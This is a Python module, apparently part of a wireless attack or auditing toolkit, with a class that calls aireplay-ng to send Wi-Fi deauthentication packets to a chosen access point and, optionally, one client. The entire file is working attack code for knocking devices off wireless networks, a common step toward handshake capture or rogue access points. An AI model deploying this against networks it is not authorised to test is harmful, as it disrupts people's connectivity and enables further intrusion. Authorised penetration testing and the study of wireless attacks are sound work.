#!/usr/bin/env python3
"""Deauthentication controller using aireplay-ng"""

import subprocess
import logging
from typing import Optional

logger = logging.getLogger(__name__)


class DeauthController:
    """Deauthentication controller using aireplay-ng"""
    
    def __init__(self, interface: str, config):
        self.interface = interface
        self.config = config
    
    def deauth_client(self, bssid: str, client_mac: Optional[str] = None) -> bool:
        """Send deauthentication packets"""
        try:
            packets = self.config.get('deauth.packets', 10)
            cmd = ["aireplay-ng", "--deauth", str(packets), "-a", bssid]
            
            if client_mac:
                cmd.extend(["-c", client_mac])
            
            cmd.append(self.interface)
            
            result = subprocess.run(
                cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                timeout=30
            )
            
            if result.returncode != 0:
                stderr_output = result.stderr.decode('utf-8', errors='ignore')
                stdout_output = result.stdout.decode('utf-8', errors='ignore')
                logger.error(
                    "Deauth failed (exit code %s). Command: %s\nSTDOUT: %s\nSTDERR: %s",
                    result.returncode,
                    ' '.join(cmd),
                    stdout_output.strip(),
                    stderr_output.strip()
                )
                return False
            
            return True
        except Exception as e:
            logger.error(f"Deauth failed: {e}")
            return False


